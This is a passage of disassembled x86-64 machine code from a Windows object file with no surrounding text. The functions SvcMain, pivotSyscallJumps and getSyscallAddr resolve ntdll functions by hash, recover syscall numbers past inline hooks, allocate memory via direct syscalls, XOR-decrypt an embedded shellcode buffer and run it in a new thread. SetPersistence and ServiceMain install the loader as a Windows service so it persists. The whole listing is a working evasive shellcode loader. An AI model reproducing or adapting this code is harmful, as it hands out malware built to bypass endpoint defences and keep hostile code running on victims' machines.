       4: 74 58                        	je	0x5e <pivotSyscallJumps+0x5e>
       6: 45 85 c0                     	testl	%r8d, %r8d
       9: 75 04                        	jne	0xf <pivotSyscallJumps+0xf>
       b: 48 83 e9 20                  	subq	$0x20, %rcx
       f: 44 8a 41 03                  	movb	0x3(%rcx), %r8b
      13: 44 8a 09                     	movb	(%rcx), %r9b
      16: 41 80 f8 e9                  	cmpb	$-0x17, %r8b
      1a: 74 06                        	je	0x22 <pivotSyscallJumps+0x22>
      1c: 41 80 f9 e9                  	cmpb	$-0x17, %r9b
      20: 75 07                        	jne	0x29 <pivotSyscallJumps+0x29>
      22: ff c2                        	incl	%edx
      24: 45 31 c0                     	xorl	%r8d, %r8d
      27: eb d7                        	jmp	0x0 <pivotSyscallJumps>
      29: 31 c0                        	xorl	%eax, %eax
      2b: 41 80 f9 4c                  	cmpb	$0x4c, %r9b
      2f: 75 2f                        	jne	0x60 <pivotSyscallJumps+0x60>
      31: 80 79 01 8b                  	cmpb	$-0x75, 0x1(%rcx)
      35: 75 29                        	jne	0x60 <pivotSyscallJumps+0x60>
      37: 80 79 02 d1                  	cmpb	$-0x2f, 0x2(%rcx)
      3b: 75 21                        	jne	0x5e <pivotSyscallJumps+0x5e>
      3d: 41 80 f8 b8                  	cmpb	$-0x48, %r8b
      41: 75 1b                        	jne	0x5e <pivotSyscallJumps+0x5e>
      43: 80 79 06 00                  	cmpb	$0x0, 0x6(%rcx)
      47: 75 17                        	jne	0x60 <pivotSyscallJumps+0x60>
      49: 0f b6 41 05                  	movzbl	0x5(%rcx), %eax
      4d: c1 e0 08                     	shll	$0x8, %eax
      50: 41 89 c0                     	movl	%eax, %r8d
      53: 0f b6 41 04                  	movzbl	0x4(%rcx), %eax
      57: 44 09 c0                     	orl	%r8d, %eax
      5a: 01 d0                        	addl	%edx, %eax
      5c: eb 02                        	jmp	0x60 <pivotSyscallJumps+0x60>
      5e: 31 c0                        	xorl	%eax, %eax
      60: c3                           	retq
      61: 90                           	nop
      62: 90                           	nop
      63: 90                           	nop
      64: 90                           	nop
      65: 90                           	nop
      66: 90                           	nop
      67: 90                           	nop
      68: 90                           	nop
      69: 90                           	nop
      6a: 90                           	nop
      6b: 90                           	nop
      6c: 90                           	nop
      6d: 90                           	nop
      6e: 90                           	nop
      6f: 90                           	nop

Disassembly of section .text$getSyscallAddr:

0000000000000000 <getSyscallAddr>:
       0: 48 89 c8                     	movq	%rcx, %rax
       3: 48 8d 51 14                  	leaq	0x14(%rcx), %rdx
       7: 80 38 0f                     	cmpb	$0xf, (%rax)
       a: 75 0c                        	jne	0x18 <getSyscallAddr+0x18>
       c: 80 78 01 05                  	cmpb	$0x5, 0x1(%rax)
      10: 75 06                        	jne	0x18 <getSyscallAddr+0x18>
      12: 80 78 02 c3                  	cmpb	$-0x3d, 0x2(%rax)
      16: 74 0a                        	je	0x22 <getSyscallAddr+0x22>
      18: 48 ff c0                     	incq	%rax
      1b: 48 39 c2                     	cmpq	%rax, %rdx
      1e: 75 e7                        	jne	0x7 <getSyscallAddr+0x7>
      20: 31 c0                        	xorl	%eax, %eax
      22: c3                           	retq
      23: 90                           	nop
      24: 90                           	nop
      25: 90                           	nop
      26: 90                           	nop
      27: 90                           	nop
      28: 90                           	nop
      29: 90                           	nop
      2a: 90                           	nop
      2b: 90                           	nop
      2c: 90                           	nop
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text$SvcMain:

0000000000000000 <SvcMain>:
       0: 41 57                        	pushq	%r15
       2: 41 56                        	pushq	%r14
       4: 41 55                        	pushq	%r13
       6: 41 54                        	pushq	%r12
       8: 55                           	pushq	%rbp
       9: 57                           	pushq	%rdi
       a: 56                           	pushq	%rsi
       b: 53                           	pushq	%rbx
       c: 48 81 ec a8 00 00 00         	subq	$0xa8, %rsp
      13: e8 00 00 00 00               	callq	0x18 <SvcMain+0x18>
		0000000000000014:  IMAGE_REL_AMD64_REL32	.text$findNtdllViaLdr
      18: 49 89 c4                     	movq	%rax, %r12
      1b: 48 85 c0                     	testq	%rax, %rax
      1e: 0f 84 30 02 00 00            	je	0x254 <SvcMain+0x254>
      24: 48 8b 35 00 00 00 00         	movq	(%rip), %rsi            # 0x2b <SvcMain+0x2b>
		0000000000000027:  IMAGE_REL_AMD64_REL32	.refptr.SHELLCODE_SIZE
      2b: 4c 89 e2                     	movq	%r12, %rdx
      2e: b9 10 39 1f ce               	movl	$0xce1f3910, %ecx       # imm = 0xCE1F3910
      33: 48 c7 84 24 88 00 00 00 00 00 00 00  	movq	$0x0, 0x88(%rsp)
      3f: 48 c7 84 24 98 00 00 00 00 00 00 00  	movq	$0x0, 0x98(%rsp)
      4b: 48 63 06                     	movslq	(%rsi), %rax
      4e: 48 89 84 24 90 00 00 00      	movq	%rax, 0x90(%rsp)
      56: e8 00 00 00 00               	callq	0x5b <SvcMain+0x5b>
		0000000000000057:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      5b: 4c 89 e2                     	movq	%r12, %rdx
      5e: b9 11 15 41 df               	movl	$0xdf411511, %ecx       # imm = 0xDF411511
      63: 49 89 c5                     	movq	%rax, %r13
      66: e8 00 00 00 00               	callq	0x6b <SvcMain+0x6b>
		0000000000000067:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      6b: 4c 89 e2                     	movq	%r12, %rdx
      6e: b9 15 03 47 6a               	movl	$0x6a470315, %ecx       # imm = 0x6A470315
      73: 49 89 c7                     	movq	%rax, %r15
      76: e8 00 00 00 00               	callq	0x7b <SvcMain+0x7b>
		0000000000000077:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      7b: 4c 89 e2                     	movq	%r12, %rdx
      7e: b9 58 3f 1c d9               	movl	$0xd91c3f58, %ecx       # imm = 0xD91C3F58
      83: 49 89 c6                     	movq	%rax, %r14
      86: e8 00 00 00 00               	callq	0x8b <SvcMain+0x8b>
		0000000000000087:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      8b: 4c 89 e9                     	movq	%r13, %rcx
      8e: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      94: 31 d2                        	xorl	%edx, %edx
      96: 49 89 c3                     	movq	%rax, %r11
      99: e8 00 00 00 00               	callq	0x9e <SvcMain+0x9e>
		000000000000009a:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      9e: 4c 89 f9                     	movq	%r15, %rcx
      a1: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      a7: 31 d2                        	xorl	%edx, %edx
      a9: 0f b7 d8                     	movzwl	%ax, %ebx
      ac: e8 00 00 00 00               	callq	0xb1 <SvcMain+0xb1>
		00000000000000ad:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      b1: 4c 89 f1                     	movq	%r14, %rcx
      b4: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      ba: 31 d2                        	xorl	%edx, %edx
      bc: 44 0f b7 d0                  	movzwl	%ax, %r10d
      c0: e8 00 00 00 00               	callq	0xc5 <SvcMain+0xc5>
		00000000000000c1:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      c5: 31 d2                        	xorl	%edx, %edx
      c7: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      cd: 4c 89 d9                     	movq	%r11, %rcx
      d0: 89 c7                        	movl	%eax, %edi
      d2: e8 00 00 00 00               	callq	0xd7 <SvcMain+0xd7>
		00000000000000d3:  IMAGE_REL_AMD64_REL32	.text$pivotSyscallJumps
      d7: 4c 89 e9                     	movq	%r13, %rcx
      da: 66 89 44 24 7e               	movw	%ax, 0x7e(%rsp)
      df: e8 00 00 00 00               	callq	0xe4 <SvcMain+0xe4>
		00000000000000e0:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
      e4: 4c 89 f9                     	movq	%r15, %rcx
      e7: 4c 8d bc 24 90 00 00 00      	leaq	0x90(%rsp), %r15
      ef: 49 89 c5                     	movq	%rax, %r13
      f2: e8 00 00 00 00               	callq	0xf7 <SvcMain+0xf7>
		00000000000000f3:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
      f7: 4c 89 f1                     	movq	%r14, %rcx
      fa: 4c 8d b4 24 88 00 00 00      	leaq	0x88(%rsp), %r14
     102: 49 89 c0                     	movq	%rax, %r8
     105: e8 00 00 00 00               	callq	0x10a <SvcMain+0x10a>
		0000000000000106:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
     10a: 4c 89 d9                     	movq	%r11, %rcx
     10d: 48 89 c5                     	movq	%rax, %rbp
     110: e8 00 00 00 00               	callq	0x115 <SvcMain+0x115>
		0000000000000111:  IMAGE_REL_AMD64_REL32	.text$getSyscallAddr
     115: 48 83 c9 ff                  	orq	$-0x1, %rcx
     119: 4d 89 f9                     	movq	%r15, %r9
     11c: 4c 89 f2                     	movq	%r14, %rdx
     11f: 4c 89 44 24 38               	movq	%r8, 0x38(%rsp)
     124: 45 31 c0                     	xorl	%r8d, %r8d
     127: 49 89 c4                     	movq	%rax, %r12
     12a: 44 89 54 24 30               	movl	%r10d, 0x30(%rsp)
     12f: c7 44 24 28 04 00 00 00      	movl	$0x4, 0x28(%rsp)
     137: c7 44 24 20 00 30 00 00      	movl	$0x3000, 0x20(%rsp)     # imm = 0x3000
     13f: e8 00 00 00 00               	callq	0x144 <SvcMain+0x144>
		0000000000000140:  IMAGE_REL_AMD64_REL32	.text
     144: 48 8b 8c 24 88 00 00 00      	movq	0x88(%rsp), %rcx
     14c: 48 85 c9                     	testq	%rcx, %rcx
     14f: 0f 84 ff 00 00 00            	je	0x254 <SvcMain+0x254>
     155: 4c 63 06                     	movslq	(%rsi), %r8
     158: 48 8b 15 00 00 00 00         	movq	(%rip), %rdx            # 0x15f <SvcMain+0x15f>
		000000000000015b:  IMAGE_REL_AMD64_REL32	.refptr.SHELLCODE_BUFFER
     15f: e8 00 00 00 00               	callq	0x164 <SvcMain+0x164>
		0000000000000160:  IMAGE_REL_AMD64_REL32	.text$task_memcpy
     164: 4c 63 06                     	movslq	(%rsi), %r8
     167: 48 8b 0d 00 00 00 00         	movq	(%rip), %rcx            # 0x16e <SvcMain+0x16e>
		000000000000016a:  IMAGE_REL_AMD64_REL32	.refptr.SHELLCODE_BUFFER
     16e: 31 d2                        	xorl	%edx, %edx
     170: e8 00 00 00 00               	callq	0x175 <SvcMain+0x175>
		0000000000000171:  IMAGE_REL_AMD64_REL32	.text$task_memset
     175: 4c 8b 05 00 00 00 00         	movq	(%rip), %r8             # 0x17c <SvcMain+0x17c>
		0000000000000178:  IMAGE_REL_AMD64_REL32	.refptr.KEY_BUFFER
     17c: 31 d2                        	xorl	%edx, %edx
     17e: 31 c0                        	xorl	%eax, %eax
     180: 39 16                        	cmpl	%edx, (%rsi)
     182: 7e 25                        	jle	0x1a9 <SvcMain+0x1a9>
     184: 48 8b 8c 24 88 00 00 00      	movq	0x88(%rsp), %rcx
     18c: 4c 63 c8                     	movslq	%eax, %r9
     18f: 47 8a 0c 08                  	movb	(%r8,%r9), %r9b
     193: 48 01 d1                     	addq	%rdx, %rcx
     196: 44 30 09                     	xorb	%r9b, (%rcx)
     199: 83 f8 07                     	cmpl	$0x7, %eax
     19c: 74 04                        	je	0x1a2 <SvcMain+0x1a2>
     19e: ff c0                        	incl	%eax
     1a0: eb 02                        	jmp	0x1a4 <SvcMain+0x1a4>
     1a2: 31 c0                        	xorl	%eax, %eax
     1a4: 48 ff c2                     	incq	%rdx
     1a7: eb d7                        	jmp	0x180 <SvcMain+0x180>
     1a9: 4c 89 6c 24 30               	movq	%r13, 0x30(%rsp)
     1ae: 4d 89 f8                     	movq	%r15, %r8
     1b1: 4c 89 f2                     	movq	%r14, %rdx
     1b4: 48 83 c9 ff                  	orq	$-0x1, %rcx
     1b8: 48 8d 84 24 84 00 00 00      	leaq	0x84(%rsp), %rax
     1c0: 89 5c 24 28                  	movl	%ebx, 0x28(%rsp)
     1c4: 41 b9 20 00 00 00            	movl	$0x20, %r9d
     1ca: 48 89 44 24 20               	movq	%rax, 0x20(%rsp)
     1cf: e8 02 00 00 00               	callq	0x1d6 <SvcMain+0x1d6>
		00000000000001d0:  IMAGE_REL_AMD64_REL32	.text
     1d4: 0f b7 44 24 7e               	movzwl	0x7e(%rsp), %eax
     1d9: 45 31 c0                     	xorl	%r8d, %r8d
     1dc: 4c 89 64 24 60               	movq	%r12, 0x60(%rsp)
     1e1: 48 c7 44 24 50 00 00 00 00   	movq	$0x0, 0x50(%rsp)
     1ea: 49 83 c9 ff                  	orq	$-0x1, %r9
     1ee: 48 8d 8c 24 98 00 00 00      	leaq	0x98(%rsp), %rcx
     1f6: ba ff 03 1f 00               	movl	$0x1f03ff, %edx         # imm = 0x1F03FF
     1fb: 89 44 24 58                  	movl	%eax, 0x58(%rsp)
     1ff: 48 8b 84 24 88 00 00 00      	movq	0x88(%rsp), %rax
     207: 48 c7 44 24 48 00 00 02 00   	movq	$0x20000, 0x48(%rsp)    # imm = 0x20000
     210: 48 c7 44 24 40 00 00 02 00   	movq	$0x20000, 0x40(%rsp)    # imm = 0x20000
     219: 48 c7 44 24 38 00 00 00 00   	movq	$0x0, 0x38(%rsp)
     222: c7 44 24 30 00 00 00 00      	movl	$0x0, 0x30(%rsp)
     22a: 48 c7 44 24 28 00 00 00 00   	movq	$0x0, 0x28(%rsp)
     233: 48 89 44 24 20               	movq	%rax, 0x20(%rsp)
     238: e8 06 00 00 00               	callq	0x243 <SvcMain+0x243>
		0000000000000239:  IMAGE_REL_AMD64_REL32	.text
     23d: 48 89 6c 24 20               	movq	%rbp, 0x20(%rsp)
     242: 44 0f b7 cf                  	movzwl	%di, %r9d
     246: 31 d2                        	xorl	%edx, %edx
     248: 45 31 c0                     	xorl	%r8d, %r8d
     24b: 48 83 c9 ff                  	orq	$-0x1, %rcx
     24f: e8 04 00 00 00               	callq	0x258 <SvcMain+0x258>
		0000000000000250:  IMAGE_REL_AMD64_REL32	.text
     254: 31 c0                        	xorl	%eax, %eax
     256: 48 81 c4 a8 00 00 00         	addq	$0xa8, %rsp
     25d: 5b                           	popq	%rbx
     25e: 5e                           	popq	%rsi
     25f: 5f                           	popq	%rdi
     260: 5d                           	popq	%rbp
     261: 41 5c                        	popq	%r12
     263: 41 5d                        	popq	%r13
     265: 41 5e                        	popq	%r14
     267: 41 5f                        	popq	%r15
     269: c3                           	retq
     26a: 90                           	nop
     26b: 90                           	nop
     26c: 90                           	nop
     26d: 90                           	nop
     26e: 90                           	nop
     26f: 90                           	nop

Disassembly of section .text$SetPersistence:

0000000000000000 <SetPersistence>:
       0: 41 55                        	pushq	%r13
       2: 41 54                        	pushq	%r12
       4: 48 83 ec 78                  	subq	$0x78, %rsp
       8: 48 8b 05 00 00 00 00         	movq	(%rip), %rax            # 0xf <SetPersistence+0xf>
		000000000000000b:  IMAGE_REL_AMD64_REL32	.refptr.SERVICE_DESCR
       f: 41 b8 3f 00 0f 00            	movl	$0xf003f, %r8d          # imm = 0xF003F
      15: 31 d2                        	xorl	%edx, %edx
      17: 31 c9                        	xorl	%ecx, %ecx
      19: 48 89 44 24 68               	movq	%rax, 0x68(%rsp)
      1e: ff 15 00 00 00 00            	callq	*(%rip)                 # 0x24 <SetPersistence+0x24>
		0000000000000020:  IMAGE_REL_AMD64_REL32	__imp_OpenSCManagerA
      24: 49 89 c5                     	movq	%rax, %r13
      27: 48 85 c0                     	testq	%rax, %rax
      2a: 0f 84 92 00 00 00            	je	0xc2 <SetPersistence+0xc2>
      30: 48 8b 15 00 00 00 00         	movq	(%rip), %rdx            # 0x37 <SetPersistence+0x37>
		0000000000000033:  IMAGE_REL_AMD64_REL32	.refptr.SERVICE_NAME
      37: 41 b8 02 00 00 00            	movl	$0x2, %r8d
      3d: 48 89 c1                     	movq	%rax, %rcx
      40: ff 15 00 00 00 00            	callq	*(%rip)                 # 0x46 <SetPersistence+0x46>
		0000000000000042:  IMAGE_REL_AMD64_REL32	__imp_OpenServiceA
      46: 49 89 c4                     	movq	%rax, %r12
      49: 48 85 c0                     	testq	%rax, %rax
      4c: 75 0b                        	jne	0x59 <SetPersistence+0x59>
      4e: 4c 89 e9                     	movq	%r13, %rcx
      51: ff 15 00 00 00 00            	callq	*(%rip)                 # 0x57 <SetPersistence+0x57>
		0000000000000053:  IMAGE_REL_AMD64_REL32	__imp_CloseServiceHandle
      57: eb 69                        	jmp	0xc2 <SetPersistence+0xc2>
      59: 41 b8 02 00 00 00            	movl	$0x2, %r8d
      5f: 83 ca ff                     	orl	$-0x1, %edx
      62: 48 89 c1                     	movq	%rax, %rcx
      65: 41 83 c9 ff                  	orl	$-0x1, %r9d
      69: 48 c7 44 24 50 00 00 00 00   	movq	$0x0, 0x50(%rsp)
      72: 48 c7 44 24 48 00 00 00 00   	movq	$0x0, 0x48(%rsp)
      7b: 48 c7 44 24 40 00 00 00 00   	movq	$0x0, 0x40(%rsp)
      84: 48 c7 44 24 38 00 00 00 00   	movq	$0x0, 0x38(%rsp)
      8d: 48 c7 44 24 30 00 00 00 00   	movq	$0x0, 0x30(%rsp)
      96: 48 c7 44 24 28 00 00 00 00   	movq	$0x0, 0x28(%rsp)
      9f: 48 c7 44 24 20 00 00 00 00   	movq	$0x0, 0x20(%rsp)
      a8: ff 15 00 00 00 00            	callq	*(%rip)                 # 0xae <SetPersistence+0xae>
		00000000000000aa:  IMAGE_REL_AMD64_REL32	__imp_ChangeServiceConfigA
      ae: 4c 8d 44 24 68               	leaq	0x68(%rsp), %r8
      b3: ba 01 00 00 00               	movl	$0x1, %edx
      b8: 4c 89 e1                     	movq	%r12, %rcx
      bb: ff 15 00 00 00 00            	callq	*(%rip)                 # 0xc1 <SetPersistence+0xc1>
		00000000000000bd:  IMAGE_REL_AMD64_REL32	__imp_ChangeServiceConfig2A
      c1: 90                           	nop
      c2: 48 83 c4 78                  	addq	$0x78, %rsp
      c6: 41 5c                        	popq	%r12
      c8: 41 5d                        	popq	%r13
      ca: c3                           	retq
      cb: 90                           	nop
      cc: 90                           	nop
      cd: 90                           	nop
      ce: 90                           	nop
      cf: 90                           	nop

Disassembly of section .text$ServiceMain:

0000000000000000 <ServiceMain>:
       0: 41 54                        	pushq	%r12
       2: 53                           	pushq	%rbx
       3: 48 83 ec 28                  	subq	$0x28, %rsp
       7: 48 8b 0d 00 00 00 00         	movq	(%rip), %rcx            # 0xe <ServiceMain+0xe>
		000000000000000a:  IMAGE_REL_AMD64_REL32	.refptr.SERVICE_NAME
       e: 48 8d 15 00 00 00 00         	leaq	(%rip), %rdx            # 0x15 <ServiceMain+0x15>
		0000000000000011:  IMAGE_REL_AMD64_REL32	.text$ServiceCtrlHandler
      15: ff 15 00 00 00 00            	callq	*(%rip)                 # 0x1b <ServiceMain+0x1b>
		0000000000000017:  IMAGE_REL_AMD64_REL32	__imp_RegisterServiceCtrlHandlerA
      1b: 48 89 05 00 00 00 00         	movq	%rax, (%rip)            # 0x22 <ServiceMain+0x22>
		000000000000001e:  IMAGE_REL_AMD64_REL32	statusHandle
      22: 48 89 c1                     	movq	%rax, %rcx
      25: 48 85 c0                     	testq	%rax, %rax
      28: 0f 84 01 01 00 00            	je	0x12f <ServiceMain+0x12f>
      2e: b8 01 00 00 20               	movl	$0x20000001, %eax       # imm = 0x20000001
      33: 4c 8d 25 00 00 00 00         	leaq	(%rip), %r12            # 0x3a <ServiceMain+0x3a>
		0000000000000036:  IMAGE_REL_AMD64_REL32	serviceStatus
      3a: c7 05 14 00 00 00 00 00 00 00	movl	$0x0, 0x14(%rip)        # 0x58 <ServiceMain+0x58>
		000000000000003c:  IMAGE_REL_AMD64_REL32	serviceStatus
      44: 48 8b 1d 00 00 00 00         	movq	(%rip), %rbx            # 0x4b <ServiceMain+0x4b>
		0000000000000047:  IMAGE_REL_AMD64_REL32	__imp_SetServiceStatus
      4b: 48 c1 e0 04                  	shlq	$0x4, %rax
      4f: 4c 89 e2                     	movq	%r12, %rdx
      52: 48 c7 05 04 00 00 00 00 00 00 00     	movq	$0x0, 0x4(%rip) # 0x61 <ServiceMain+0x61>
		0000000000000055:  IMAGE_REL_AMD64_REL32	serviceStatus
      5d: 48 89 05 00 00 00 00         	movq	%rax, (%rip)            # 0x64 <ServiceMain+0x64>
		0000000000000060:  IMAGE_REL_AMD64_REL32	serviceStatus
      64: 48 c7 05 0c 00 00 00 00 00 00 00     	movq	$0x0, 0xc(%rip) # 0x7b <ServiceMain+0x7b>
		0000000000000067:  IMAGE_REL_AMD64_REL32	serviceStatus
      6f: ff d3                        	callq	*%rbx
      71: 85 c0                        	testl	%eax, %eax
      73: 0f 84 b6 00 00 00            	je	0x12f <ServiceMain+0x12f>
      79: 45 31 c9                     	xorl	%r9d, %r9d
      7c: 45 31 c0                     	xorl	%r8d, %r8d
      7f: ba 01 00 00 00               	movl	$0x1, %edx
      84: 31 c9                        	xorl	%ecx, %ecx
      86: ff 15 00 00 00 00            	callq	*(%rip)                 # 0x8c <ServiceMain+0x8c>
		0000000000000088:  IMAGE_REL_AMD64_REL32	__imp_CreateEventA
      8c: 48 89 05 00 00 00 00         	movq	%rax, (%rip)            # 0x93 <ServiceMain+0x93>
		000000000000008f:  IMAGE_REL_AMD64_REL32	.data$css_ServiceStopEvent
      93: 48 85 c0                     	testq	%rax, %rax
      96: 75 23                        	jne	0xbb <ServiceMain+0xbb>
      98: 48 c7 05 00 00 00 00 01 00 00 00     	movq	$0x1, (%rip)    # 0xa3 <ServiceMain+0xa3>
		000000000000009b:  IMAGE_REL_AMD64_REL32	serviceStatus
      a3: ff 15 00 00 00 00            	callq	*(%rip)                 # 0xa9 <ServiceMain+0xa9>
		00000000000000a5:  IMAGE_REL_AMD64_REL32	__imp_GetLastError
      a9: c7 05 10 00 00 00 01 00 00 00	movl	$0x1, 0x10(%rip)        # 0xc3 <ServiceMain+0xc3>
		00000000000000ab:  IMAGE_REL_AMD64_REL32	serviceStatus
      b3: 89 05 0c 00 00 00            	movl	%eax, 0xc(%rip)         # 0xc5 <ServiceMain+0xc5>
		00000000000000b5:  IMAGE_REL_AMD64_REL32	serviceStatus
      b9: eb 5d                        	jmp	0x118 <ServiceMain+0x118>
      bb: b8 01 00 00 40               	movl	$0x40000001, %eax       # imm = 0x40000001
      c0: 48 8b 0d 00 00 00 00         	movq	(%rip), %rcx            # 0xc7 <ServiceMain+0xc7>
		00000000000000c3:  IMAGE_REL_AMD64_REL32	statusHandle
      c7: 4c 89 e2                     	movq	%r12, %rdx
      ca: c7 05 10 00 00 00 00 00 00 00	movl	$0x0, 0x10(%rip)        # 0xe4 <ServiceMain+0xe4>
		00000000000000cc:  IMAGE_REL_AMD64_REL32	serviceStatus
      d4: c7 05 08 00 00 00 00 00 00 00	movl	$0x0, 0x8(%rip)         # 0xe6 <ServiceMain+0xe6>
		00000000000000d6:  IMAGE_REL_AMD64_REL32	serviceStatus
      de: 48 c1 e0 02                  	shlq	$0x2, %rax
      e2: 48 89 05 04 00 00 00         	movq	%rax, 0x4(%rip)         # 0xed <ServiceMain+0xed>
		00000000000000e5:  IMAGE_REL_AMD64_REL32	serviceStatus
      e9: ff d3                        	callq	*%rbx
      eb: 85 c0                        	testl	%eax, %eax
      ed: 74 40                        	je	0x12f <ServiceMain+0x12f>
      ef: e8 00 00 00 00               	callq	0xf4 <ServiceMain+0xf4>
		00000000000000f0:  IMAGE_REL_AMD64_REL32	.text$SetPersistence
      f4: e8 00 00 00 00               	callq	0xf9 <ServiceMain+0xf9>
		00000000000000f5:  IMAGE_REL_AMD64_REL32	.text$SvcMain
      f9: 48 c7 05 00 00 00 00 01 00 00 00     	movq	$0x1, (%rip)    # 0x104 <ServiceMain+0x104>
		00000000000000fc:  IMAGE_REL_AMD64_REL32	serviceStatus
     104: c7 05 08 00 00 00 00 00 00 00	movl	$0x0, 0x8(%rip)         # 0x116 <ServiceMain+0x116>
		0000000000000106:  IMAGE_REL_AMD64_REL32	serviceStatus
     10e: c7 05 10 00 00 00 03 00 00 00	movl	$0x3, 0x10(%rip)        # 0x128 <ServiceMain+0x128>
		0000000000000110:  IMAGE_REL_AMD64_REL32	serviceStatus
     118: 48 8b 0d 00 00 00 00         	movq	(%rip), %rcx            # 0x11f <ServiceMain+0x11f>
		000000000000011b:  IMAGE_REL_AMD64_REL32	statusHandle
     11f: 4c 89 e2                     	movq	%r12, %rdx
     122: 48 89 d8                     	movq	%rbx, %rax
     125: 48 83 c4 28                  	addq	$0x28, %rsp
     129: 5b                           	popq	%rbx
     12a: 41 5c                        	popq	%r12
     12c: 48 ff e0                     	jmpq	*%rax
     12f: 48 83 c4 28                  	addq	$0x28, %rsp
     133: 5b                           	popq	%rbx
     134: 41 5c                        	popq	%r12
     136: c3                           	retq
     137: 90                           	nop
     138: 90                           	nop
     139: 90                           	nop
     13a: 90                           	nop
     13b: 90                           	nop
     13c: 90                           	nop
     13d: 90                           	nop
     13e: 90                           	nop
     13f: 90                           	nop

Disassembly of section .text.startup.main:

0000000000000000 <main>:
       0: 48 83 ec 48                  	subq	$0x48, %rsp
       4: e8 00 00 00 00               	callq	0x9 <main+0x9>
		0000000000000005:  IMAGE_REL_AMD64_REL32	__main
       9: 48 8b 05 00 00 00 00         	movq	(%rip), %rax            # 0x10 <main+0x10>
		000000000000000c:  IMAGE_REL_AMD64_REL32	.refptr.SERVICE_NAME
      10: 48 8d 4c 24 20               	leaq	0x20(%rsp), %rcx
      15: 48 c7 44 24 30 00 00 00 00   	movq	$0x0, 0x30(%rsp)
      1e: 48 c7 44 24 38 00 00 00 00   	movq	$0x0, 0x38(%rsp)
      27: 48 89 44 24 20               	movq	%rax, 0x20(%rsp)
      2c: 48 8d 05 00 00 00 00         	leaq	(%rip), %rax            # 0x33 <main+0x33>
		000000000000002f:  IMAGE_REL_AMD64_REL32	.text$ServiceMain
      33: 48 89 44 24 28               	movq	%rax, 0x28(%rsp)
      38: ff 15 00 00 00 00            	callq	*(%rip)                 # 0x3e <main+0x3e>
		000000000000003a:  IMAGE_REL_AMD64_REL32	__imp_StartServiceCtrlDispatcherA
      3e: 85 c0                        	testl	%eax, %eax
      40: 0f 95 c0                     	setne	%al
      43: 0f b6 c0                     	movzbl	%al, %eax
      46: 48 83 c4 48                  	addq	$0x48, %rsp
      4a: c3                           	retq
      4b: 90                           	nop
      4c: 90                           	nop
      4d: 90                           	nop
      4e: 90                           	nop
      4f: 90                           	nop
